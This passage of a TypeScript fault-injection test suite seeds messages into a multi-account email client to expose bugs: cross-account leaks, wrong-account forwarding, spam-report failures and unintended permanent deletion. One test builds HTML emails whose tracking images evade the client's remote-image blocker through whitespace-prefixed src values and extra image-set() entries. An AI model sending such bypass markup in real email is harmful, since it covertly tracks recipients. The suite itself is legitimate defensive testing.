    const msgId = `<w61-exch-${mb.providerKind}-${ts}@chaos.test>`;
    const raw = [
      `From: Exchange Sender <exch-sender-${mb.providerKind}@chaos.test>`,
      `To: ${mb.email}`,
      `Subject: ${subject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: ${msgId}`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 61 Exchange custom-folder MoveToFolderDialog test message for ${mb.accountId}.`,
    ].join("\r\n");

    await safeAttack("wave61-exchange-inject", mb.accountId, `${mb.providerKind}-inject`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        rawBase64: Buffer.from(raw, "utf8").toString("base64"),
      });
    });

    if (folderId) {
      partBItems.push({ mb, subject, folderId, folderName });
    }
  }

  // Sync so all injected messages and custom folders land in SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));

  // Execute Part A: Unified Mailbox Move to Trash for each non-active account
  for (const { mb, subject } of partAItems) {
    let uiOk = false;
    let threadId: string | null = null;
    let uiError: string | undefined;

    await safeAttack("wave61-unified-move", mb.accountId, `${mb.providerKind}-unified-move`, async () => {
      const res = await adminFaultJson<{ ok: boolean; threadId: string | null; error?: string }>(
        ep.adminUrl,
        "/fault/ui-unified-move-to-folder",
        {
          activeEmail: activeMb.email,
          targetAccountId: mb.accountId,
          targetEmail: mb.email,
          subject,
          destinationQuery: "Trash",
        },
      );
      uiOk = res.ok;
      threadId = res.threadId ?? null;
      uiError = res.error;
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-unified-move", {
      activeAccountId: activeMb.accountId,
      targetAccountId: mb.accountId,
      targetProviderKind: mb.providerKind,
      targetEmail: mb.email,
      subject,
      threadId,
      destination: "TRASH",
      uiOk,
      uiError,
    });
  }

  // Execute Part B: Exchange custom-folder move via MoveToFolderDialog
  for (const { mb, subject, folderId, folderName } of partBItems) {
    let uiOk = false;
    let threadId: string | null = null;
    let uiError: string | undefined;

    await safeAttack("wave61-exchange-folder-move", mb.accountId, `${mb.providerKind}-folder-move`, async () => {
      const res = await adminFaultJson<{ ok: boolean; threadId: string | null; error?: string }>(
        ep.adminUrl,
        "/fault/ui-exchange-folder-move",
        {
          accountId: mb.accountId,
          email: mb.email,
          subject,
          folderId,
          folderName,
        },
      );
      uiOk = res.ok;
      threadId = res.threadId ?? null;
      uiError = res.error;
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-exchange-folder-move", {
      accountId: mb.accountId,
      providerKind: mb.providerKind,
      email: mb.email,
      subject,
      threadId,
      folderId,
      folderName,
      uiOk,
      uiError,
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Settle sync
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));
}

/**
 * Wave 62: Live UI Unified Mailbox ("All Accounts") Message Context-Menu Forward —
 * Cross-Account Identity Leak & Attachment Loss.
 *
 * Targets `src/components/ui/ContextMenuPortal.tsx` (`MessageMenu.handleForward`,
 * lines 734-754): while `handleReply` (line 696) and `handleReplyAll` (line 720)
 * use `accountId ?? activeAccountId`, `handleForward` erroneously uses
 * `activeAccountId` for both `loadForwardAttachments(activeAccountId, messageId)`
 * (line 738) and `openComposer({ accountId: activeAccountId, ... })` (line 745).
 *
 * When a user is in Unified Mailbox ("All Accounts") with `activeAccountId` pinned
 * to Account A (Gmail), opens a thread belonging to Account B (IMAP, Proton, EWS,
 * MS Graph) containing a file attachment, right-clicks the message card, and clicks
 * "Forward":
 *   1. `loadForwardAttachments` queries Account A instead of Account B and silently
 *      drops the attachment.
 *   2. Composer opens bound to Account A instead of Account B, leaking Account A's
 *      identity and transmitting the forwarded email through Account A's mail server.
 */
async function runWave62UiUnifiedContextMenuForward(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const seenProviders = new Set<string>();
  const targets = manifest.mailboxes.filter((m) => {
    if (seenProviders.has(m.providerKind)) return false;
    seenProviders.add(m.providerKind);
    return true;
  });

  const activeMb = targets.find((m) => m.providerKind === "gmail") ?? targets[0];
  if (!activeMb) return;
  const nonActiveTargets = targets.filter((m) => m.accountId !== activeMb.accountId);
  const ts = Date.now();

  const items: Array<{
    mb: (typeof nonActiveTargets)[number];
    subject: string;
    originalBodyToken: string;
    attachmentFilename: string;
    attachmentPayload: string;
    forwardNoteToken: string;
    forwardTo: string;
  }> = [];

  for (const mb of nonActiveTargets) {
    const subject = `W62-UNIFIED-CTX-FWD-${mb.providerKind.toUpperCase()}-${ts}`;
    const originalBodyToken = `W62_ORIG_BODY_${mb.providerKind.toUpperCase()}_${ts}`;
    const attachmentFilename = `w62-brief-${mb.providerKind}.txt`;
    const attachmentPayload = `W62_ATT_PAYLOAD_${mb.providerKind.toUpperCase()}_${ts}`;
    const forwardNoteToken = `W62_FWD_NOTE_${mb.providerKind.toUpperCase()}_${ts}`;
    const forwardTo = `w62-dest-${mb.providerKind}@chaos.test`;

    const raw = buildMimeMessage({
      from: `Unified Sender <w62-sender-${mb.providerKind}@chaos.test>`,
      to: [mb.email],
      subject,
      date: new Date(ts - 10_000),
      messageId: `<w62-orig-${mb.providerKind}-${ts}@chaos.test>`,
      textBody: `Wave 62 confidential message for ${mb.accountId}: ${originalBodyToken}`,
      htmlBody: `<p>Wave 62 confidential message for ${mb.accountId}: <strong>${originalBodyToken}</strong></p>`,
      attachments: [
        {
          filename: attachmentFilename,
          contentType: "text/plain",
          content: Buffer.from(attachmentPayload, "utf8"),
        },
      ],
    });

    await safeAttack("wave62-unified-ctx-fwd-inject", mb.accountId, `${mb.providerKind}-inject`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
    });

    items.push({
      mb,
      subject,
      originalBodyToken,
      attachmentFilename,
      attachmentPayload,
      forwardNoteToken,
      forwardTo,
    });
  }

  // Sync so all injected messages and attachments land in SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));

  for (const item of items) {
    let uiOk = false;
    let composerFromText = "";
    let uiError: string | undefined;

    await safeAttack("wave62-unified-ctx-fwd", item.mb.accountId, `${item.mb.providerKind}-ctx-fwd`, async () => {
      const res = await adminFaultJson<{ ok: boolean; composerFromText: string; error?: string }>(
        ep.adminUrl,
        "/fault/ui-unified-context-menu-forward",
        {
          activeEmail: activeMb.email,
          targetAccountId: item.mb.accountId,
          targetEmail: item.mb.email,
          subject: item.subject,
          forwardTo: item.forwardTo,
          forwardNoteToken: item.forwardNoteToken,
        },
      );
      uiOk = res.ok;
      composerFromText = res.composerFromText ?? "";
      uiError = res.error;
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-unified-context-menu-forward", {
      activeAccountId: activeMb.accountId,
      activeProviderKind: activeMb.providerKind,
      activeEmail: activeMb.email,
      targetAccountId: item.mb.accountId,
      targetProviderKind: item.mb.providerKind,
      targetEmail: item.mb.email,
      subject: item.subject,
      originalBodyToken: item.originalBodyToken,
      attachmentFilename: item.attachmentFilename,
      attachmentPayload: item.attachmentPayload,
      forwardNoteToken: item.forwardNoteToken,
      forwardTo: item.forwardTo,
      uiOk,
      uiError,
      composerFromText,
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Settle sync
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));
}

/**
 * Wave 63: Live UI Unified Mailbox Composer Cross-Account Signature & Template Leak.
 *
 * Targets:
 *   - `src/components/composer/SignatureSelector.tsx:10`
 *     (`const activeAccountId = useAccountStore((s) => s.activeAccountId)`)
 *   - `src/components/composer/TemplatePicker.tsx:13`
 *     (`const activeAccountId = useAccountStore((s) => s.activeAccountId)`)
 *
 * While `Composer.tsx:90-98` resolves its account from `useComposerStore((s) => s.accountId)`,
 * both `SignatureSelector` and `TemplatePicker` ignore `composerStore.accountId` and query
 * `useAccountStore.activeAccountId`. When replying to Account B (IMAP, Proton, EWS, MS Graph)
 * from Unified Mailbox ("All Accounts") while `activeAccountId` is pinned to Account A (Gmail):
 *   1. `SignatureSelector` exposes Account A's private signature instead of Account B's,
 *      allowing Account A's signature HTML to be injected into Account B's outgoing email.
 *   2. `TemplatePicker` exposes Account A's private template instead of Account B's,
 *      allowing Account A's private template HTML to be inserted into Account B's outgoing email.
 */
async function runWave63UiUnifiedComposerSigTemplateLeak(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const seenProviders = new Set<string>();
  const targets = manifest.mailboxes.filter((m) => {
    if (seenProviders.has(m.providerKind)) return false;
    seenProviders.add(m.providerKind);
    return true;
  });

  const activeMb = targets.find((m) => m.providerKind === "gmail") ?? targets[0];
  if (!activeMb) return;
  const nonActiveTargets = targets.filter((m) => m.accountId !== activeMb.accountId);
  const ts = Date.now();

  const activeSigName = `W63-${activeMb.providerKind.toUpperCase()}-PRIVATE-SIG`;
  const activeSigToken = `W63_LEAKED_${activeMb.providerKind.toUpperCase()}_SIG_${ts}`;
  const activeTmplName = `W63-${activeMb.providerKind.toUpperCase()}-PRIVATE-TMPL`;
  const activeTmplToken = `W63_LEAKED_${activeMb.providerKind.toUpperCase()}_TMPL_${ts}`;

  // Step 1: Seed private signature & template on the active account (Account A / Gmail)
  await safeAttack("wave63-seed-sig-tmpl", activeMb.accountId, `${activeMb.providerKind}-seed`, async () => {
    const res = await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/seed-sig-template", {
      accountId: activeMb.accountId,
      sigId: `w63-sig-${activeMb.accountId}-${ts}`,
      sigName: activeSigName,
      sigBodyHtml: `<p>-- ${activeSigToken}</p>`,
      tmplId: `w63-tmpl-${activeMb.accountId}-${ts}`,
      tmplName: activeTmplName,
      tmplSubject: `Private ${activeMb.providerKind} Subject`,
      tmplBodyHtml: `<p>Private template body: ${activeTmplToken}</p>`,
    });
    if (!res.ok) throw new Error(`Failed to seed signature/template for ${activeMb.accountId}`);
  });

  const items: Array<{
    mb: (typeof nonActiveTargets)[number];
    subject: string;
    replyNoteToken: string;
    targetSigName: string;
    targetSigToken: string;
    targetTmplName: string;
    targetTmplToken: string;
  }> = [];

  // Step 2: Seed own signature & template + inject an INBOX email on each non-active account
  for (const mb of nonActiveTargets) {
    const subject = `W63-UNIFIED-SIG-TMPL-${mb.providerKind.toUpperCase()}-${ts}`;
    const replyNoteToken = `W63_REPLY_NOTE_${mb.providerKind.toUpperCase()}_${ts}`;
    const targetSigName = `W63-${mb.providerKind.toUpperCase()}-OWN-SIG`;
    const targetSigToken = `W63_OWN_${mb.providerKind.toUpperCase()}_SIG_${ts}`;
    const targetTmplName = `W63-${mb.providerKind.toUpperCase()}-OWN-TMPL`;
    const targetTmplToken = `W63_OWN_${mb.providerKind.toUpperCase()}_TMPL_${ts}`;

    await safeAttack("wave63-seed-sig-tmpl", mb.accountId, `${mb.providerKind}-seed`, async () => {
      const res = await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/seed-sig-template", {
        accountId: mb.accountId,
        sigId: `w63-sig-${mb.accountId}-${ts}`,
        sigName: targetSigName,
        sigBodyHtml: `<p>-- ${targetSigToken}</p>`,
        tmplId: `w63-tmpl-${mb.accountId}-${ts}`,
        tmplName: targetTmplName,
        tmplSubject: `Own ${mb.providerKind} Subject`,
        tmplBodyHtml: `<p>Own template body: ${targetTmplToken}</p>`,
      });
      if (!res.ok) throw new Error(`Failed to seed signature/template for ${mb.accountId}`);
    });

    const raw = buildMimeMessage({
      from: `External Partner <w63-sender-${mb.providerKind}@chaos.test>`,
      to: [mb.email],
      subject,
      date: new Date(ts - 10_000),
      messageId: `<w63-orig-${mb.providerKind}-${ts}@chaos.test>`,
      textBody: `Wave 63 thread for ${mb.accountId}. Please reply.`,
      htmlBody: `<p>Wave 63 thread for <strong>${mb.accountId}</strong>. Please reply.</p>`,
    });

    await safeAttack("wave63-inject", mb.accountId, `${mb.providerKind}-inject`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
    });

    items.push({
      mb,
      subject,
      replyNoteToken,
      targetSigName,
      targetSigToken,
      targetTmplName,
      targetTmplToken,
    });
  }

  // Sync so all injected messages land in SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));

  // Step 3: For each non-active account, open reply in Unified Mailbox and inspect SignatureSelector & TemplatePicker
  for (const item of items) {
    let uiOk = false;
    let signatureOptions: string[] = [];
    let templateOptions: string[] = [];
    let uiError: string | undefined;

    await safeAttack("wave63-unified-sig-tmpl", item.mb.accountId, `${item.mb.providerKind}-reply`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        signatureOptions: string[];
        templateOptions: string[];
        error?: string;
      }>(ep.adminUrl, "/fault/ui-unified-composer-sig-template", {
        activeEmail: activeMb.email,
        activeSigName,
        activeTmplName,
        targetAccountId: item.mb.accountId,
        targetEmail: item.mb.email,
        targetSigName: item.targetSigName,
        targetTmplName: item.targetTmplName,
        subject: item.subject,
        replyNoteToken: item.replyNoteToken,
      });
      uiOk = res.ok;
      signatureOptions = res.signatureOptions ?? [];
      templateOptions = res.templateOptions ?? [];
      uiError = res.error;
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-unified-composer-sig-template", {
      activeAccountId: activeMb.accountId,
      activeProviderKind: activeMb.providerKind,
      activeEmail: activeMb.email,
      activeSigName,
      activeSigToken,
      activeTmplName,
      activeTmplToken,
      targetAccountId: item.mb.accountId,
      targetProviderKind: item.mb.providerKind,
      targetEmail: item.mb.email,
      targetSigName: item.targetSigName,
      targetSigToken: item.targetSigToken,
      targetTmplName: item.targetTmplName,
      targetTmplToken: item.targetTmplToken,
      subject: item.subject,
      replyNoteToken: item.replyNoteToken,
      uiOk,
      uiError,
      signatureOptions,
      templateOptions,
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Settle sync
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));
}

/**
 * Wave 64: Live UI Unified Mailbox ("All Accounts") Command Palette "Report Spam"
 * Cross-Account & Tuple-ID Failure Across All 5 Providers.
 *
 * Targets `CommandPalette.tsx` (lines 86-96), where the "Report Spam" command reads
 * `getSelectedThreadId()` (which in Unified Mailbox is the JSON-encoded tuple
 * `JSON.stringify([thread.accountId, thread.id])`, not a bare threadId) and
 * `useAccountStore.getState().activeAccountId` (the sidebar's active account, not
 * the open thread's owning account), causing `spamThread()` to silently fail across
 * all 5 providers.
 */
async function runWave64UiUnifiedCommandPaletteSpam(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const seenProviders = new Set<string>();
  const targets = manifest.mailboxes.filter((m) => {
    if (seenProviders.has(m.providerKind)) return false;
    seenProviders.add(m.providerKind);
    return true;
  });

  const activeMb = targets.find((m) => m.providerKind === "gmail") ?? targets[0];
  if (!activeMb) return;
  const ts = Date.now();

  const seeded: Array<{ mb: (typeof targets)[number]; subject: string }> = [];

  // Step 1: Inject 1 fresh INBOX email per primary account across all 5 providers
  for (const mb of targets) {
    const subject = `W64-UNIFIED-CP-SPAM-${mb.providerKind.toUpperCase()}-${ts}`;
    const raw = buildMimeMessage({
      from: `Suspicious Promo <w64-spam-${mb.providerKind}@chaos.test>`,
      to: [mb.email],
      subject,
      date: new Date(ts - 5_000),
      messageId: `<w64-spam-${mb.providerKind}-${ts}@chaos.test>`,
      textBody: `Wave 64 spam test for ${mb.accountId}. Report via Command Palette in Unified Mailbox.`,
      htmlBody: `<p>Wave 64 spam test for <strong>${mb.accountId}</strong>. Report via Command Palette in Unified Mailbox.</p>`,
    });

    await safeAttack("wave64-inject", mb.accountId, `${mb.providerKind}-inject`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
    });

    seeded.push({ mb, subject });
  }

  // Step 2: Sync so all 5 injected messages land in SQLite INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));

  // Step 3: Open each thread in Unified Mailbox ("All Accounts") while activeAccountId is pinned to activeMb,
  //         then invoke "Report Spam" from the Command Palette
  for (const item of seeded) {
    let uiOk = false;
    let threadId: string | null = null;
    let immediateSqliteLabels: string[] = [];
    let uiError: string | undefined;

    await safeAttack("wave64-unified-cp-spam", item.mb.accountId, `${item.mb.providerKind}-report-spam`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        threadId: string | null;
        immediateSqliteLabels: string[];
        error?: string;
      }>(ep.adminUrl, "/fault/ui-unified-command-palette-spam", {
        activeEmail: activeMb.email,
        targetAccountId: item.mb.accountId,
        targetEmail: item.mb.email,
        subject: item.subject,
      });
      uiOk = res.ok;
      threadId = res.threadId ?? null;
      immediateSqliteLabels = res.immediateSqliteLabels ?? [];
      uiError = res.error;
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-unified-command-palette-spam", {
      activeAccountId: activeMb.accountId,
      activeProviderKind: activeMb.providerKind,
      activeEmail: activeMb.email,
      targetAccountId: item.mb.accountId,
      targetProviderKind: item.mb.providerKind,
      targetEmail: item.mb.email,
      subject: item.subject,
      threadId,
      uiOk,
      uiError,
      immediateSqliteLabels,
    });
  }

  // Step 4: Restore default active account and run reconciliation sync
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
}

/**
 * Wave 65: Live UI ActionBar "Delete permanently (#)" in Trash View — Partial-Thread INBOX Destruction.
 *
 * Targets a catastrophic server + local data-loss bug in `ActionBar.tsx:161` (`handleDelete`)
 * (and identically in `useKeyboardShortcuts.ts:369,395` and `ContextMenuPortal.tsx:368`):
 *  - When a conversation has BOTH a received message in INBOX and a trashed reply in Trash,
 *    the thread appears in Trash view (`thread_labels` has both `INBOX` and `TRASH`).
 *  - Opening that thread in Trash view and clicking ActionBar "Delete permanently (#)"
 *    calls `permanentDeleteThread(activeAccountId, thread.id, [])` with an empty `messageIds` array.
 *  - `emailActions.ts:303-308` deletes the entire thread row from local SQLite, and
 *    `imapSmtpProvider.ts:403-416`, `ewsProvider.ts:201-210`, and `msgraphProvider.ts:201-210`
 *    resolve ALL messages in the thread (without filtering to Trash-only messages) and
 *    permanently delete the non-trashed INBOX message on the remote server!
 */
async function runWave65UiActionBarPermanentDeletePreservesInbox(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  console.log("[chaos-attacker] === Wave 65: Live UI ActionBar 'Delete permanently (#)' Partial-Thread INBOX Preservation ===");

  // Gmail disables permanent delete in SuiteMail (`canDelete = activeLabel !== "trash" || !isGmail`),
  // so test all 4 providers where ActionBar "Delete permanently (#)" is enabled.
  const providerKinds: Array<MailboxSpec["providerKind"]> = ["imap", "proton", "ews", "msgraph"];
  const targets = providerKinds
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const tag = Date.now().toString(36);
  const now = Date.now();

  const plans = targets.map((mb) => {
    const originalSubject = `Wave65OrigInbox-${mb.accountId}-${tag}`;
    const trashedReplySubject = `Re: ${originalSubject}`;
    const pureTrashSubject = `Wave65PureTrash-${mb.accountId}-${tag}`;
    const originalMessageId = `<wave65-orig-${mb.accountId}-${tag}@wave65.test>`;
    const trashedReplyMessageId = `<wave65-trashed-reply-${mb.accountId}-${tag}@wave65.test>`;
    const pureTrashMessageId = `<wave65-pure-trash-${mb.accountId}-${tag}@wave65.test>`;
    return {
      mb,
      originalSubject,
      trashedReplySubject,
      pureTrashSubject,
      originalMessageId,
      trashedReplyMessageId,
      pureTrashMessageId,
    };
  });

  // Phase 1: Seed 1 received INBOX email + 1 trashed reply in the SAME thread + 1 unrelated pure-Trash control
  for (const plan of plans) {
    const {
      mb,
      originalSubject,
      trashedReplySubject,
      pureTrashSubject,
      originalMessageId,
      trashedReplyMessageId,
      pureTrashMessageId,
    } = plan;
    await safeAttack("wave65-actionbar-permdelete-preserve", mb.accountId, `${mb.providerKind}-seed-partial-trash-thread`, async () => {
      const origRaw = buildMimeMessage({
        from: `Important Client <client-${mb.accountId}@wave65.test>`,
        to: [mb.email],
        subject: originalSubject,
        date: new Date(now - 90_000),
        messageId: originalMessageId,
        textBody: `Important contract email in INBOX for ${mb.accountId} (Wave 65) — must NOT be deleted when permanently deleting the trashed reply!`,
      });
      const trashedReplyRaw = buildMimeMessage({
        from: `Important Client <client-${mb.accountId}@wave65.test>`,
        to: [mb.email],
        subject: trashedReplySubject,
        date: new Date(now - 30_000),
        messageId: trashedReplyMessageId,
        inReplyTo: originalMessageId,
        references: [originalMessageId],
        textBody: `Trashed reply in the same thread for ${mb.accountId} (Wave 65) — only this message is in Trash.`,
      });
      const pureTrashRaw = buildMimeMessage({
        from: `Promo Bot <promo-${mb.accountId}@wave65.test>`,
        to: [mb.email],
        subject: pureTrashSubject,
        date: new Date(now - 20_000),
        messageId: pureTrashMessageId,
        textBody: `Unrelated trashed email for ${mb.accountId} (Wave 65) — must remain untouched in Trash.`,
      });

      await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/inject-partial-trash-thread", {
        providerKind: mb.providerKind,
        email: mb.email,
        originalRawBase64: origRaw.toString("base64"),
        trashedReplyRawBase64: trashedReplyRaw.toString("base64"),
        pureTrashRawBase64: pureTrashRaw.toString("base64"),
      });

      return `orig=${originalSubject}, trashedReply=${trashedReplySubject}, pureTrash=${pureTrashSubject}`;
    });
  }

  // Phase 2: Sync so SuiteMail ingests all mixed (INBOX+TRASH) and pure-Trash threads
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 3: Open the partial-trash thread in Trash view and click ActionBar "Delete permanently (#)"
  for (const plan of plans) {
    const { mb, originalSubject, trashedReplySubject, pureTrashSubject } = plan;
    await safeAttack("wave65-actionbar-permdelete-preserve", mb.accountId, `${mb.providerKind}-ui-actionbar-permdelete`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(ep.adminUrl, "/fault/ui-actionbar-permanent-delete", {
        accountId: mb.accountId,
        email: mb.email,
        originalSubject,
        trashedReplySubject,
        pureTrashSubject,
      });
      await adminFault(ep.adminUrl, "/fault/record-ui-actionbar-permanent-delete-preserve", {
        accountId: mb.accountId,
        providerKind: mb.providerKind,
        email: mb.email,
        originalSubject,
        trashedReplySubject,
        pureTrashSubject,
        uiDeleteOk: res.ok,
        uiDeleteError: res.error,
      });
      return `actionBarPermDelete ok=${res.ok}${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Phase 4: Sync after permanent delete so post-delete state converges
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 66: Live UI Composer Quoted Preview Leading-Whitespace / Tab / Multi-Entry `image-set()`
 * Remote Tracking Beacon Bypass across all 5 providers.
 *
 * Targets `src/utils/imageBlocker.ts:44-93` + `src/components/composer/Composer.tsx:1196-1201`:
 * 1. `stripRemoteImages()` regexes (`/(<img\b[^>]*?)(\ssrc\s*=\s*)(["'])(https?:\/\/[^"']*)\3/gi`)
 *    do NOT allow leading ASCII whitespace (`" http://..."` or `"&#x09;http://..."`), which
 *    DOMPurify preserves and Chromium trims per WHATWG URL spec before fetching!
 * 2. `stripCssRemoteUrls()` regex (`/image-set\(\s*(["'])\s*(?:https?:)?\/\/[^"']*\1/gi`)
 *    only strips the 1st entry of `image-set(...)`, leaving 2nd+ entries intact!
 */
async function runWave66UiQuotedWhitespaceBeaconBypass(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  console.log("[chaos-attacker] === Wave 66: Live UI Composer Quoted Leading-Whitespace & image-set() Beacon Bypass ===");

  const providerKinds: Array<MailboxSpec["providerKind"]> = ["gmail", "imap", "proton", "ews", "msgraph"];
  const targets = providerKinds
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const tag = Date.now().toString(36);
  const now = Date.now();

  const plans = targets.map((mb) => {
    const subject = `Wave66QuotedWsBeacon-${mb.accountId}-${tag}`;
    const spaceBeaconUrl = `${ep.adminUrl}/ws-img-beacon/wave66-space-${mb.accountId}-${tag}.png`;
    const tabBeaconUrl = `${ep.adminUrl}/ws-img-beacon/wave66-tab-${mb.accountId}-${tag}.png`;
    const imgsetBeaconUrl = `${ep.adminUrl}/ws-img-beacon/wave66-imgset-${mb.accountId}-${tag}.png`;
    return { mb, subject, spaceBeaconUrl, tabBeaconUrl, imgsetBeaconUrl };
  });

  // Phase 1: Deliver crafted HTML emails to INBOX across all 5 providers
  for (const plan of plans) {
    const { mb, subject, spaceBeaconUrl, tabBeaconUrl, imgsetBeaconUrl } = plan;
    await safeAttack("wave66-ui-quoted-ws-beacon", mb.accountId, `${mb.providerKind}-deliver-ws-beacon`, async () => {
      const raw = buildMimeMessage({
        from: `Whitespace Tracker <w66-tracker@wave66.test>`,
        to: [mb.email],
        subject,
        date: new Date(now - 5_000),
        messageId: `<wave66-${mb.accountId}-${tag}@wave66.test>`,
        textBody: `Wave 66 quoted whitespace & image-set beacon test for ${mb.accountId}.`,
        htmlBody: [
          `<html><body>`,
          `<p>Wave 66 quoted whitespace &amp; image-set beacon test for ${mb.accountId}.</p>`,
          `<img src=" ${spaceBeaconUrl}" width="16" height="16" alt="w66-space">`,
          `<img src="&#x09;${tabBeaconUrl}" width="16" height="16" alt="w66-tab">`,
          `<div style="background-image: image-set('data:image/gif;base64,R0lGODlhAQABAAAAACw=' 0.1x, '${imgsetBeaconUrl}' 1x); width: 24px; height: 24px;">w66-imgset-probe</div>`,
          `</body></html>`,
        ].join(""),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `subject=${subject}`;
    });
  }

  // Sync so SuiteMail ingests all 5 messages into SQLite INBOX (retry once if initial sync is still settling)
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 6000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Phase 2: Right-click Reply -> click "Show quoted text" in Composer and inspect DOM + live HTTP beacons
  for (const plan of plans) {
    const { mb, subject } = plan;
    await safeAttack("wave66-ui-quoted-ws-beacon", mb.accountId, `${mb.providerKind}-ui-reply-expand-quote-ws`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        observation?: {
          quoteExpanded: boolean;
          leakedImgSrcs: string[];
          leakedInlineStyles: string[];
          leakedComputedBgUrls: string[];
        };
      }>(ep.adminUrl, "/fault/ui-reply-expand-quote-ws", {
        accountId: mb.accountId,
        providerKind: mb.providerKind,
        email: mb.email,
        subject,
      });
      const obs = res.observation;
      return `ok=${res.ok} expanded=${obs?.quoteExpanded ?? false} leakedImg=${obs?.leakedImgSrcs.length ?? 0} leakedInline=${obs?.leakedInlineStyles.length ?? 0} leakedBg=${obs?.leakedComputedBgUrls.length ?? 0}${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 67: Live UI Unified Mailbox ("All Accounts") Trash & Toast "Undo"
 * Recovery Across All 5 Providers.
 *
 * Targets `src/services/emailActions.ts:804-864` (`trashThread`):
 *   1. `trashThread` gates the toast's `"Undo"` button on `thread` being present in
 *      `useThreadStore` (`action: thread ? { label: "Undo", ... } : undefined`).
 *      In Unified Mailbox ("All Accounts"), `useThreadStore` only holds threads from
 *      whichever single account was previously active, so trashing any thread owned by
 *      another account shows `"Moved to Trash"` with NO `"Undo"` button at all.
 *   2. Even when `thread` happens to be in `useThreadStore` (the active account),
 *      `trashThread`'s Undo handler never dispatches `window.dispatchEvent(new Event("suitemail-thread-changed"))`,
 *      so `UnifiedMailbox` never reloads and the restored thread stays missing from the list.
 */
async function runWave67UiUnifiedUndoTrash(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const seenProviders = new Set<string>();
  const targets = manifest.mailboxes.filter((m) => {
